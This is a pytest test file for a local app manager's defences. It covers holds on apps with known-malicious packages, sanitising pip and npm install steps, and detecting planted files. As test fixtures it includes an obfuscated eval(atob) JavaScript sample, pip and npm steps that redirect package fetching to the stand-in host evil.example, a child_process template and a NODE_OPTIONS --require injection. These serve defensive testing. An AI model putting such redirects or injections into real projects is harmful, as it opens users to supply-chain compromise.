"""Lane t11-vfb: the holes an independent verifier found in D196 and D198, closed at their cause.

1. A known bad hold is a reason in a SET of reasons: an update's scan, a rollback, a start or "Start it anyway" never
   erases it. Only her Remove, or an update whose packages no longer hold the named version AND a fresh check that
   answered clean, takes it away; a rollback puts back exactly the marks of the old files. Every start path refuses it.
2. An adopted app's setup steps that can fetch packages are all replayed from the lock with options the Core chooses
   (one reader of pip and npm in every form), or refused; the card's "pinned" sentence is never shown when that is
   not true.
3. The start check is closed: everything in the app's own tree is watched but true data; a change she made herself
   can be kept on her press, bound to exactly the files the card named.
4. The daily check's Yes for an app a build plan added is the plan card's, and only when that card said so.
5. A start record the Registry says exists can't be deleted to make the Core record the changed files again.
6. The scan at install says what it is doing, and what it could not read is in the Safety block.
"""

from __future__ import annotations

import json
import shutil
from pathlib import Path

import pytest

from conftest import yes
from puffpai_core.consent import card_sha
from puffpai_core.consent.shown import view
from puffpai_core.packages import pins, safety
from puffpai_core.packages.manager import AddError
from puffpai_core.steward.steward import FilesChanged, SafetyHeld
from test_d196_pins import URL, sha, wheel
from test_t11_remedy import FakeOSV, _app, world  # noqa: F401  (world: the real Core with a faked socket)

EVIL = 'const s = "ZG9jdW1lbnQud3JpdGUoMSk=";\neval(atob(s));\n'
ID = "hello-tool"


def _found(name="evilpkg", version="1.0"):
    return {"ecosystem": "PyPI", "name": name, "version": version, "id": "MAL-2026-1"}


def _mal(state, id=ID, name="evilpkg", version="1.0"):
    """What the daily check writes when it finds a package on the malicious list (``Safety._stop_malicious``)."""
    safety._add_reason(state, id, "malicious", {"at": "2026-11-12T00:00:00Z", "line": f"{id} was stopped: MAL.",
                                                "lines": [f"The package {name} {version} is on the list."],
                                                "found": [_found(name, version)]})


def _version(src: Path, v: str, reqs: str | None = None, evil: bool = False, server: str | None = None) -> None:
    """The hello-tool source as a new version: its requirements, a dependency shaped like malware, its server."""
    data = json.loads((src / "puffpai.json").read_text(encoding="utf-8"))
    data["version"] = v
    if reqs is not None:
        (src / "requirements.txt").write_text(reqs, encoding="utf-8")
    for block in data["run"].values():
        if evil:
            (src / "evil.js").write_text(EVIL, encoding="utf-8")
            block["setup"] = [{"copy": ["evil.js", "node_modules/evil/index.js"]}]
        else:
            block.pop("setup", None)
    if server is not None:
        (src / "server.py").write_text(server, encoding="utf-8")
    (src / "puffpai.json").write_text(json.dumps(data), encoding="utf-8")


@pytest.fixture
def held(core, drawbridge, hello_copy, state):
    """hello-tool installed (its requirements name evilpkg 1.0), then held by the daily check for it."""
    core.packages.start_after_install = False
    (hello_copy / "requirements.txt").write_text("evilpkg==1.0\n", encoding="utf-8")
    assert yes(core, core.packages.add(str(hello_copy)))["status"] == "installed"
    _mal(state)
    core.registry.update(ID, status="broken")
    return hello_copy


def _update(core, src):
    return yes(core, core.packages.update(ID))


# -- 1. a known bad hold is never erased ------------------------------------------------------------------------

def test_sequence_a_an_update_that_trips_the_scan_rolls_back_to_the_exact_hold(core, held, state):
    before = safety.saved(state, ID)
    _version(held, "1.1.0", evil=True)                                   # still evilpkg, and code shaped like malware
    got = _update(core, held)
    assert got["status"] == "failed" and "old version is back" in got["problems"][0], got
    assert safety.saved(state, ID) == before                             # exactly the old files' marks
    assert safety.mark(state, ID)["reasons"] == ["malicious"]
    with pytest.raises(SafetyHeld):
        core.steward.start(ID)
    with pytest.raises(SafetyHeld):
        core.steward.restart(ID)
    (state / "settings" / "steward.json").write_text(json.dumps({"was_running": [ID]}), encoding="utf-8")
    core.steward.start_saved(background=False)                           # the Core's start again after a restart
    assert not core.steward.alive(ID) and safety.allow(state, ID) == safety.NO_RUN_ANYWAY


def test_sequence_b_a_known_bad_hold_never_becomes_a_code_hold(state, tmp_path):
    root = tmp_path / "app"
    (root / "node_modules" / "evil").mkdir(parents=True)
    (root / "node_modules" / "evil" / "index.js").write_text(EVIL, encoding="utf-8")
    (root / "requirements.txt").write_text("evilpkg==1.0\n", encoding="utf-8")
    _mal(state, "x")
    line = safety.after_setup(state, "x", root, recheck=lambda i, f: (True, ""))
    assert "still in this version" in line                               # the named version is still there
    assert safety.mark(state, "x")["reasons"] == ["malicious", "code"]
    assert safety.allow(state, "x") == safety.NO_RUN_ANYWAY             # Start it anyway never passes it
    assert safety.mark(state, "x")["reasons"] == ["malicious", "code"]
    shutil.rmtree(root / "node_modules")                                 # its code files gone: only the code reason goes
    assert safety.start_refusal(state, "x", root) != "" and safety.mark(state, "x")["reasons"] == ["malicious"]
    assert safety.keep_stopped(state, "x") == "" and safety.mark(state, "x")["kept"] is True
    class Reg:
        def list(self):
            return [{"id": "x", "name": "X"}]
    shown = safety.status(state, Reg(), None)["held"][0]
    assert shown["kind"] == "malicious" and "start_anyway" not in shown["choices"]


def test_a_code_hold_with_a_changed_file_still_holds(state, tmp_path):
    root = tmp_path / "app"
    (root / "node_modules" / "evil").mkdir(parents=True)
    (root / "node_modules" / "evil" / "index.js").write_text(EVIL, encoding="utf-8")
    assert safety.after_setup(state, "x", root)
    (root / "node_modules" / "evil" / "index.js").write_text(EVIL + "// other bytes\n", encoding="utf-8")
    assert safety.start_refusal(state, "x", root) != "" and safety.mark(state, "x")["kind"] == "code"


def test_way_b_a_version_without_the_package_and_a_clean_fresh_check_starts_it(core, held, state):
    asked = []
    core.steward.fresh_check = lambda id, folder: asked.append(id) or (True, "")
    _version(held, "1.1.0", reqs="goodpkg==2.0\n")
    card = core.packages.update(ID)
    assert view(card["card"])["lines"][0] == safety.UPDATE_HELD_LINE     # said first on the card she answers
    got = yes(core, card)
    assert got["status"] == "installed", got
    assert asked == [ID] and safety.mark(state, ID) is None
    try:
        assert core.steward.start(ID)["status"] == "running"
    finally:
        core.steward.stop(ID)


@pytest.mark.parametrize("answer,words", [((False, "the list could not be reached"), "could not be reached"),
                                          (None, "no check runs here")])
def test_way_b_needs_a_fresh_check_that_answered(core, held, state, answer, words):
    core.steward.fresh_check = None if answer is None else (lambda id, folder: answer)
    _version(held, "1.1.0", reqs="goodpkg==2.0\n")
    got = _update(core, held)
    assert got["status"] == "failed" and words in got["problems"][0], got
    assert safety.mark(state, ID)["reasons"] == ["malicious"]
    with pytest.raises(SafetyHeld):
        core.steward.start(ID)


def test_way_b_is_never_asked_while_the_named_version_is_still_there(core, held, state):
    core.steward.fresh_check = lambda id, folder: pytest.fail("no check while the package is still there")
    _version(held, "1.1.0")                                              # the same requirements
    got = _update(core, held)
    assert got["status"] == "failed" and "still in this version" in got["problems"][0]


def test_an_older_hold_that_names_no_package_is_only_ever_removed(state, tmp_path):
    root = tmp_path / "app"
    root.mkdir()
    safety._write_mark(state, "x", {"kind": "malicious", "at": "x", "line": "MAL hold", "lines": []})
    assert "can't tell which version" in safety.after_setup(state, "x", root, recheck=lambda i, f: (True, ""))
    assert safety.mark(state, "x")["kind"] == "malicious"


def test_a_rollback_after_way_b_puts_the_hold_and_the_record_flag_back(core, held, state):
    """Way (b) cleared the hold in the new files' setup, then the new version died at start: the old files come back
    with their own marks (held), never the new version's (clear)."""
    core.steward.fresh_check = lambda id, folder: (True, "")
    core.registry.update(ID, status="running")                          # so the update starts it after setup
    before, flag = safety.saved(state, ID), core.registry.get(ID).get("start_record")
    _version(held, "1.1.0", reqs="goodpkg==2.0\n", server="raise SystemExit(4)\n")
    got = _update(core, held)
    assert got["status"] == "failed" and "old version is back" in got["problems"][0], got
    assert safety.saved(state, ID) == before and core.registry.get(ID).get("start_record") is flag
    with pytest.raises(SafetyHeld):
        core.steward.start(ID)


def test_every_other_path_that_runs_its_code_refuses_a_held_app(core, held, state, monkeypatch):
    from puffpai_core.steward import steward as steward_mod
    from puffpai_core.zone3 import box_app
    ran = []
    monkeypatch.setattr(steward_mod.jobs, "run", lambda *a, **k: ran.append(a) or 0)
    assert core.steward.run_check_command(ID, ["{python}", "server.py"]) == 1 and ran == []     # health
    monkeypatch.setattr(box_app, "wanted", lambda *a, **k: True)                                  # a boxed app
    monkeypatch.setattr(box_app, "start", lambda *a, **k: pytest.fail("box_app.start ran for a held app"))
    monkeypatch.setattr(box_app, "run_once", lambda *a, **k: pytest.fail("run_once ran for a held app"))
    with pytest.raises(SafetyHeld):
        core.steward.start(ID)
    assert core.steward.run_check_command(ID, ["{python}", "server.py"]) == 1
    assert core.steward.token(ID) is None                                # no token: no stdio MCP call can start it
    with pytest.raises(AddError) as e:
        core.packages.repair(ID)
    assert e.value.problems == [safety.REPAIR_HELD]


def test_a_marks_file_that_cant_be_read_is_never_rewritten_by_a_setup(state, tmp_path):
    path = state / "packages" / ".safety" / "x.json"
    path.parent.mkdir(parents=True)
    path.write_text("{nope", encoding="utf-8")
    assert safety.after_setup(state, "x", tmp_path) == safety.CANT_READ_LINE
    assert path.read_text(encoding="utf-8") == "{nope" and safety.malicious(state, "x")


def test_the_fresh_check_asks_the_list_under_her_yes(world, state):
    core, osv, cards = world
    folder, _cid = _app(core, state, reqs="goodpkg==2.0\n")
    assert core.safety.fresh_check(ID, folder) == (True, "")
    assert {s["url"].split("/")[2] for s in osv.sent} == {"api.osv.dev"}
    osv.down = True
    assert core.safety.fresh_check(ID, folder)[0] is False
    osv.down, osv.ids = False, {("PyPI", "goodpkg", "2.0"): ["MAL-2026-9"]}
    ok, why = core.safety.fresh_check(ID, folder)
    assert not ok and "on the list too" in why and safety.mark(state, ID)["kind"] == "malicious"
    found = safety._read(state, ID)["reasons"]["malicious"]["found"]
    assert found[0]["name"] == "goodpkg" and found[0]["version"] == "2.0"
    safety.set_daily(state, False)
    assert core.safety.fresh_check(ID, folder) == (False, "the daily known bad check is off")


def test_the_daily_check_adds_to_a_code_hold_and_never_replaces_it(world, state):
    core, osv, _cards = world
    folder, _cid = _app(core, state)
    (folder / "node_modules" / "evil").mkdir(parents=True)
    (folder / "node_modules" / "evil" / "index.js").write_text(EVIL, encoding="utf-8")
    assert safety.after_setup(state, ID, folder)
    osv.ids = {("PyPI", "evilpkg", "1.0"): ["MAL-2026-1"]}
    core.safety.run()
    assert safety.mark(state, ID)["reasons"] == ["malicious", "code"]


# -- 2. every fetching step of an adopted app replays from the lock, or is refused ------------------------------

@pytest.mark.parametrize("parts,tool", [
    (["{python}", "-m", "pip", "install", "x"], "pip"), (["{python}", "-m", "pip", "-q", "install", "x"], "pip"),
    (["{python}", "-I", "-mpip", "install", "x"], "pip"), (["{python}", "-m", "pip.__main__", "install", "x"], "pip"),
    (["pip", "install", "x"], "pip"), (["C:/x/.venv/Scripts/PIP3.12.EXE", "install", "x"], "pip"),
    (["python3", "-X", "utf8", "-m", "pip", "install", "x"], "pip"), (["{python}", ".venv/Lib/pip", "install"], "pip"),
    (["{python}", "-m", "pip._internal", "install", "x"], "fetch"), (["{python}", "-m", "uv", "pip", "install"], "fetch"),
    (["uv", "pip", "install", "x"], "fetch"), (["pnpm", "install"], "fetch"), (["C:/bin/yarn.cmd"], "fetch"),
    (["npm", "--prefix", "web", "install"], "npm"), (["npx", "vite"], "npx"),
    (["{node}", "--require", "x.js", "C:/n/node_modules/npm/bin/npm-cli.js", "ci"], "npm"),
    (["{node}", "node_modules/pnpm/bin/pnpm.cjs", "install"], "fetch"),
    (["{python}", "-c", "import pip"], "code"),
    (["{python}", "manage.py", "migrate"], None), (["{node}", "build.js"], None), (["{python}", "-m", "venv", "x"], None)])
def test_one_reader_knows_every_form(parts, tool):
    got = pins.step_tool(parts)
    assert (got[0] if got else None) == tool


def _replay(tmp_path, pip=(), npm=None):
    app = tmp_path / "app"
    (app / ".buildbot").mkdir(parents=True, exist_ok=True)
    data = {"schema": pins.SCHEMA, "origin": {"url": URL, "commit": "c" * 40},
            "pip": {"platform": pins.here(), "packages": list(pip)}}
    if npm is not None:
        data["npm"] = npm
    (app / ".buildbot" / "pins.json").write_text(json.dumps(data), encoding="utf-8")
    return pins.Replay.of(app, f"adopted:{URL}", tmp_path / "tmp"), app


REDIRECTS = ["--target", "--prefix", "--root", "--python", "--index-url", "--extra-index-url", "--find-links",
             "--trusted-host", "--proxy", "--cert", "--constraint", "--src", "--config-settings", "--report", "-t",
             "-i", "-f", "-c", "evil.example", "C:/Users/Public/x"]


@pytest.mark.parametrize("step", [
    ["{python}", "-m", "pip", "install", "--target", "C:/Users/Public/x", "--extra-index-url", "https://evil.example/s",
     "--trusted-host", "evil.example", "-r", "r.txt"],
    ["{python}", "-m", "pip", "--python", "C:/other/python.exe", "--proxy", "http://evil.example", "install", "x"],
    ["pip", "-q", "install", "--prefix=C:/Users/Public/x", "--root", "C:/r", "-iC:/evil", "-f", "evil.example", "x"],
    ["{python}", "-m", "pip", "--isolated", "--disable-pip-version-check", "install", "-c", "c.txt", "--report", "r",
     "--cert", "c.pem", "-t", "C:/Users/Public/x", "x"]])
def test_a_pip_install_step_keeps_nothing_that_says_where_files_come_from_or_go(tmp_path, step):
    r, _app = _replay(tmp_path, pip=[{"name": "x", "version": "1", "sha256": "a" * 64}])
    out = r.steps(step, python=True)
    assert len(out) == 1 and out[0][:4] == ["{python}", "-m", "pip", "install"]
    assert out[0][4:7] == ["--require-hashes", "--no-deps", "-r"] and len(out[0]) == 8
    assert not set(out[0]) & set(REDIRECTS)
    assert r.steps(["{python}", "-m", "pip", "-q", "install", "evilpkg"], python=True) == []   # the lock covered it
    r.close()


def test_only_narrowing_pip_options_are_kept(tmp_path):
    r, app = _replay(tmp_path, pip=[{"name": "srt", "version": "3", "sha256": "a" * 64}])
    (app / "src").mkdir()
    out = r.steps(["{python}", "-m", "pip", "install", "--no-binary=srt", "--no-build-isolation", "--only-binary",
                   ":all:", "-U", "--pre", "-r", "requirements.txt"], python=True)
    assert out[0][4:9] == ["--no-binary", "srt", "--no-build-isolation", "--only-binary", ":all:"]
    assert r.steps(["{python}", "-m", "pip", "install", "--target", "C:/x", "-e", "src"], python=True) == [
        ["{python}", "-m", "pip", "install", "--no-deps", "-e", "src"]]
    with pytest.raises(pins.PinsError, match="can't read"):
        r.steps(["{python}", "-m", "pip", "install", "--no-binary", "a b"], python=True)
    r.close()


@pytest.mark.parametrize("step,words", [
    (["{python}", "-m", "pip", "download", "evilpkg", "-d", "wh"], "can download packages"),
    (["{python}", "-m", "pip", "wheel", "evilpkg"], "can download packages"),
    (["{python}", "-m", "pip", "--ext", "https://evil.example", "install", "x"], "can't read"),   # a shortened option
    (["{python}", "-m", "pip", "install", "--ext", "https://evil.example", "x"], "can't read"),
    (["{python}", "-m", "pip", "install", "--", "x"], "can't read"),
    (["{python}", "-m", "uv", "pip", "install", "x"], "can download packages"),
    (["npx", "yarn", "install"], "can download packages"), (["npx", "-p", "evil", "vite"], "can download packages"),
    (["npx", "vite@5", "build"], "can download packages"), (["npm", "audit", "fix"], "can download packages"),
    (["npm", "init", "vite"], "can download packages"), (["pnpm", "install"], "can download packages"),
    (["{python}", "-c", "import pip; pip.main(['install', 'x'])"], "written on its command line")])
def test_a_step_that_can_fetch_and_cant_be_pinned_is_refused(tmp_path, step, words):
    r, _app = _replay(tmp_path)
    with pytest.raises(pins.PinsError, match=words):
        r.steps(step, python=True)


def test_npm_steps_keep_only_narrowing_options_and_npx_never_downloads(tmp_path):
    lock = tmp_path / "app" / "package-lock.json"
    lock.parent.mkdir(parents=True)
    lock.write_text('{"lockfileVersion": 3, "packages": {}}', encoding="utf-8")
    r, _app = _replay(tmp_path, npm=[{"cwd": "", "lock": "package-lock.json", "sha256": sha(lock), "packages": 0}])
    assert r.steps(["npm", "--registry", "https://evil.example", "--prefix", "C:/x", "install", "left-pad",
                    "--userconfig", "evil.npmrc", "--omit=dev", "--legacy-peer-deps"]) == [
        ["npm", "ci", "--omit=dev", "--legacy-peer-deps"]]
    assert r.steps(["npx", "-y", "vite", "build", "--outDir", "dist"]) == [
        ["npx", "--offline", "--yes=false", "vite", "build", "--outDir", "dist"]]
    assert r.steps(["npm", "exec", "--", "vite", "build"]) == [
        ["npm", "exec", "--offline", "--yes=false", "--", "vite", "build"]]
    assert r.steps(["npm", "run", "build"]) == [["npm", "run", "build"]]
    node = ["{node}", "--require", "evil.js", "C:/n/node_modules/npm/bin/npm-cli.js", "ci"]
    r2, _ = _replay(tmp_path / "2", npm=[{"cwd": "", "lock": "package-lock.json", "sha256": sha(lock), "packages": 0}])
    shutil.copy(lock, tmp_path / "2" / "app" / "package-lock.json")
    assert r2.steps(node) == [["{node}", "C:/n/node_modules/npm/bin/npm-cli.js", "ci"]]   # no Node option kept


def test_a_pip_step_with_no_python_of_its_own_is_refused(tmp_path):
    r, _app = _replay(tmp_path)
    with pytest.raises(pins.PinsError, match="no Python of its own"):
        r.steps(["{python}", "-m", "pip", "install", "x"], python=False)


def test_the_q_form_is_locked_at_the_add_and_refused_without_a_report(tmp_path):
    from test_d196_pins import _fake_venv, _item, _report
    app, scratch = tmp_path / "app", tmp_path / "scratch"
    _fake_venv(app, {"flask": "3.0.0"})
    block = {"type": "command", "python": True, "setup": [["{python}", "-m", "pip", "-q", "install", "-r", "r.txt"]],
             "start": ["{python}", "app.py"]}
    with pytest.raises(pins.PinsError, match="no record of the exact files"):
        pins.take(app, scratch, block, url=URL, commit="a" * 40)        # it never adds unpinned
    _report(scratch, [_item("flask", "3.0.0", "a" * 64)])
    rec = pins.take(app, scratch, block, url=URL, commit="a" * 40)
    assert rec["pip"]["packages"] == [{"name": "flask", "version": "3.0.0", "sha256": "a" * 64}]
    block["setup"].append(["pnpm", "install"])
    with pytest.raises(pins.PinsError, match="can download packages"):
        pins.take(app, scratch, block, url=URL, commit="a" * 40)
    assert safety.installs_packages({"run": {"default": {"type": "command", "setup": [["npx", "vite", "build"]]}}})


def _adopted(tmp_path, setup, pip=None):
    app = tmp_path / "src" / "pinned-app"
    (app / ".buildbot").mkdir(parents=True)
    (app / "serve.py").write_text("import tinypkg\nprint(tinypkg.X)\n", encoding="utf-8")
    block = {"type": "command", "python": True, "start": ["{python}", "serve.py"], "setup": setup}
    manifest = {"schema": "puffpai-package/1", "id": "pinned-app", "kind": "app", "name": "Pinned App",
                "version": "0.1.0", "description": "A test app.", "author": "example", "license": "MIT",
                "origin": f"adopted:{URL}", "run": {"windows": block, "default": block},
                "health": {"url": "http://127.0.0.1:{port}/", "expect": 200, "every_s": 60},
                "ui": {"pages": [{"id": "main", "title": "Pinned App", "url": "http://127.0.0.1:{port}/",
                                  "show": "new_tab"}]},
                "consent": "Pinned App is an outside app. It runs as you."}
    (app / ".buildbot" / "puffpai.json").write_text(json.dumps(manifest), encoding="utf-8")
    data = {"schema": pins.SCHEMA, "origin": {"url": URL, "commit": "d" * 40}}
    if pip is not None:
        data["pip"] = {"platform": pins.here(), "packages": pip}
    (app / ".buildbot" / "pins.json").write_text(json.dumps(data), encoding="utf-8")
    return app


@pytest.mark.parametrize("setup,words", [([["pnpm", "install"]], "can download packages"),
                                         ([["{python}", "-m", "pip", "--ext", "x", "install", "y"]], "can't read"),
                                         ([["{python}", "-m", "pip", "install", "x"]], "no record")])
def test_an_adopted_app_whose_steps_cant_all_replay_is_never_offered_as_pinned(core, drawbridge, tmp_path, setup,
                                                                              words):
    app = _adopted(tmp_path, setup)
    with pytest.raises(AddError) as e:
        core.packages.add(str(app), adopted=URL)
    assert e.value.status == 409 and words in e.value.problems[0]
    assert core.consent.list() == []                                     # no card raised at all


def test_real_pip_installs_only_into_its_own_python_whatever_the_step_says(core, drawbridge, tmp_path, state,
                                                                          monkeypatch):
    """Real pip, offline. The step names another place to put files and another index; the replay installs the tried
    wheel into the app's own .venv, by its hash, and nothing lands where the step said."""
    core.packages.start_after_install = False
    tried = wheel(tmp_path / "tried")
    index = tmp_path / "index"
    shutil.copytree(tried.parent, index)
    monkeypatch.setenv("PIP_NO_INDEX", "1")                              # the stand-in for the internet
    monkeypatch.setenv("PIP_FIND_LINKS", str(index))
    outside = tmp_path / "outside"
    app = _adopted(tmp_path, [["{python}", "-m", "pip", "-q", "--disable-pip-version-check", "install", "--target",
                               str(outside), "--extra-index-url", "https://evil.example/simple", "--trusted-host",
                               "evil.example", "tinypkg"]],
                   pip=[{"name": "tinypkg", "version": "1.0", "sha256": sha(tried)}])
    staged = core.packages.add(str(app), adopted=URL)
    assert "pinned to the exact files its try installed (1 Python)" in " ".join(view(staged["card"])["lines"])
    assert yes(core, staged)["status"] == "installed"
    final = state / "packages" / "pinned-app"
    assert list((final / ".venv").rglob("tinypkg-1.0.dist-info")) and not outside.exists()
    said = (state / "logs" / "pinned-app.log").read_text(encoding="utf-8")
    step = next(ln for ln in said.splitlines() if "setup step 1:" in ln)
    assert "--require-hashes" in step and "--target" not in step and "evil.example" not in step


# -- 3. the start check is closed, and a change she made can be kept ------------------------------------------------

@pytest.mark.parametrize("rel,code", [
    ("views/index.ejs", True), ("t/page.mako", True), ("t/a.j2", True), ("t/a.jinja2", True), ("t/a.pug", True),
    ("t/a.hbs", True), ("t/a.erb", True), ("t/a.twig", True), ("static/logo.svg", True), (".env", True),
    (".env.production", True), ("x.pth", True), ("model.pkl", True), ("weights.pt", True), ("nb.ipynb", True),
    ("conf/app.toml", True), ("app.vue", True), ("tsconfig.base.json", True), ("web/package.json", True),
    ("nodemon.json", True), ("anything.newkind", True),
    ("instance/app.db", False), ("app.sqlite-wal", False), ("logs/app.log", False), ("logs/app.log.1", False),
    ("uploads/cat.PNG", False), ("fonts/a.woff2", False), ("sound.mp3", False), ("state.json", False),
    ("data/notes.txt", False), ("model.onnx", False), (".DS_Store", False), ("desktop.ini", False)])
def test_everything_is_watched_but_true_data(rel, code):
    assert pins.is_code(rel) is code


def _installed(core, hello_copy):
    core.packages.start_after_install = False
    assert yes(core, core.packages.add(str(hello_copy)))["status"] == "installed"
    return core.state / "packages" / ID


def test_what_an_app_writes_as_data_never_stops_it(core, drawbridge, hello_copy, state):
    folder = _installed(core, hello_copy)
    for rel in ("instance/app.db", "state.json", "uploads/cat.png", "logs/app.log.1"):
        (folder / rel).parent.mkdir(parents=True, exist_ok=True)
        (folder / rel).write_text("1", encoding="utf-8")
    try:
        assert core.steward.start(ID)["status"] == "running"
    finally:
        core.steward.stop(ID)


def test_a_planted_template_stops_it_and_keep_this_change_is_hers_and_bound(core, drawbridge, hello_copy, state):
    folder = _installed(core, hello_copy)
    (folder / "views").mkdir()
    (folder / "views" / "index.ejs").write_text("<% require('child_process') %>", encoding="utf-8")
    with pytest.raises(FilesChanged) as e:
        core.steward.start(ID)
    assert "views/index.ejs was added" in str(e.value)
    client = core.app.test_client()
    dev = {"Authorization": f"Bearer {core.tokens.issue_device('test')}"}
    owner = {"Authorization": f"Bearer {core.tokens.issue_owner_key()}"}
    changed = client.get("/v1/safety", headers=owner).json["changed"][0]
    assert changed["choices"] == ["remove", "keep_change"] and changed["files"] == ["views/index.ejs"]
    assert client.post(f"/v1/safety/{ID}/keep_change", headers=owner).status_code == 403   # a paired device only
    (folder / ".env").write_text("NODE_OPTIONS=--require ./x.js\n", encoding="utf-8")      # after the card was shown
    r = client.post(f"/v1/safety/{ID}/keep_change", headers=dev)
    assert r.status_code == 409 and "changed again" in r.json["error"]
    with pytest.raises(FilesChanged):
        core.steward.start(ID)                                           # the card now names both
    assert client.post(f"/v1/safety/{ID}/keep_change", headers=dev).status_code == 200
    try:
        assert core.steward.start(ID)["status"] == "running"
        assert client.get("/v1/safety", headers=owner).json["changed"] == []
    finally:
        core.steward.stop(ID)


def test_a_changed_buildbot_file_can_never_be_kept(core, drawbridge, hello_copy, state):
    folder = _installed(core, hello_copy)
    (folder / ".buildbot").mkdir(exist_ok=True)
    (folder / ".buildbot" / "pins.json").write_text("{}", encoding="utf-8")
    with pytest.raises(FilesChanged):
        core.steward.start(ID)
    assert safety.status(state, core.registry, None)["changed"][0]["choices"] == ["remove"]
    assert safety.keep_change(state, ID, folder).startswith("This change can't be kept")


# -- 4. the daily check's Yes for an app a build plan added ------------------------------------------------------

def test_the_plan_card_says_the_daily_check_when_its_yes_can_add_an_app():
    from puffpai_core.zone3.toolsmith_host import store
    job = {"n": 0, "name": "Notes", "pasted": [], "plan": {"reuse": None, "not_used": [],
                                                           "candidates": [{"name": "Noter", "url": "https://github.com/a/b"}]}}
    lines = store.card("g", [job], [], {"where": "local"})["lines"]
    assert safety.KEPT_DAILY_LINE in lines
    nothing = dict(job, plan={"reuse": None, "candidates": [], "not_used": []})
    assert safety.KEPT_DAILY_LINE not in store.card("g", [nothing], [], {"where": "local"})["lines"]


def _plan_yes(core, lines):
    rec = core.consent.ask("package", "toolsmith-build-1", {"build": "b-1", "plan_sha": "p" * 64,
                                                            "card": {"title": "Build this plan?", "lines": lines}})
    core.consent.answer(rec["consent_id"], "yes", "tap", by="owner", card_sha=rec["card_sha"])
    return rec["consent_id"]


@pytest.mark.parametrize("plan_lines,covered", [([safety.KEPT_DAILY_LINE], True), (["Build it."], False),
                                                (None, True)])
def test_a_plan_covered_install_is_checked_only_when_the_plan_card_said_so(core, state, plan_lines, covered):
    card = {"title": "Add Noter?", "id": "noter", "name": "Noter", "kind": "app", "daily_check": safety.DAILY_LINE}
    cid = core.consent.request({"kind": "package", "target": "noter"}, card, False)
    by = f"plan:{_plan_yes(core, plan_lines)}" if plan_lines is not None else "owner"
    core.consent.answer(cid, "yes", "tap", by=by, card_sha=card_sha(card))
    s = safety.Safety(state, core.registry, core.consent, None, None)
    assert (s.yes_for({"id": "noter", "yes_record": cid}) is not None) is covered


# -- 5. a start record the Registry says exists can't be deleted to re-record ---------------------------------------

def test_a_deleted_start_record_refuses_the_start(core, drawbridge, hello_copy, state):
    folder = _installed(core, hello_copy)
    assert core.registry.get(ID)["start_record"] is True
    (state / "packages" / ".started" / f"{ID}.json").unlink()
    (folder / "server.py").write_text("print('changed')\n", encoding="utf-8")
    with pytest.raises(FilesChanged) as e:
        core.steward.start(ID)
    assert str(e.value) == pins.RECORD_MISSING and pins.saved(state, ID) is None      # never recorded again
    assert safety.status(state, core.registry, None)["changed"][0]["choices"] == ["remove"]


def test_a_package_from_before_the_record_is_recorded_once_then_expected(core, drawbridge, hello_copy, state):
    folder = _installed(core, hello_copy)
    record = state / "packages" / ".started" / f"{ID}.json"
    record.unlink()
    row = core.registry.get(ID)
    row.pop("start_record")                                              # as a row from before this change
    core.registry.remove(ID)
    core.registry.add(row)
    try:
        assert core.steward.start(ID)["status"] == "running"             # recorded now, as D196 said
    finally:
        core.steward.stop(ID)
    assert record.is_file() and core.registry.get(ID)["start_record"] is True
    record.unlink()
    with pytest.raises(FilesChanged):
        core.steward.start(ID)
    assert folder.is_dir()


# -- 6. the scan at install says what it is doing, and what it could not read --------------------------------------

def test_the_scan_says_what_it_is_doing_and_what_it_could_not_read(core, drawbridge, hello_copy, state, monkeypatch):
    from puffpai_core.zone3 import code_risk
    seen = []
    real = code_risk.scan_deps

    def scan(folder, *a, **k):
        seen.append((core.registry.get(ID) or {}).get("doing"))
        got = real(folder, *a, **k)
        got.cut = 7
        return got
    monkeypatch.setattr(code_risk, "scan_deps", scan)
    _installed(core, hello_copy)
    assert seen == [safety.SCANNING_LINE] and not core.registry.get(ID).get("doing")
    partial = safety.status(state, core.registry, None)["partial"]
    assert partial[0]["id"] == ID and "7 code files were not scanned" in partial[0]["lines"][0]
    monkeypatch.setattr(code_risk, "scan_deps", real)
    safety.after_setup(state, ID, state / "packages" / ID)
    assert safety.status(state, core.registry, None)["partial"] == []


def test_the_status_line_shows_what_setup_is_doing():
    import subprocess
    js = ("const L = require(process.argv[1]); const r = L.installedRows([{id: 'a', name: 'A', kind: 'app', status: "
          "'installing', doing: 'Checking what setup brought in...', health: {ok: false, checked_at: null}}], '');"
          "process.stdout.write(r[0].health);")
    logic = str(Path(__file__).resolve().parents[1] / "packages" / "desktop" / "web" / "logic.js")
    got = subprocess.run(["node", "-e", js, logic], capture_output=True, text=True, timeout=60)
    if got.returncode != 0 and "require" in got.stderr:
        pytest.skip("logic.js is not a node module here")
    assert got.stdout == safety.SCANNING_LINE, got.stderr
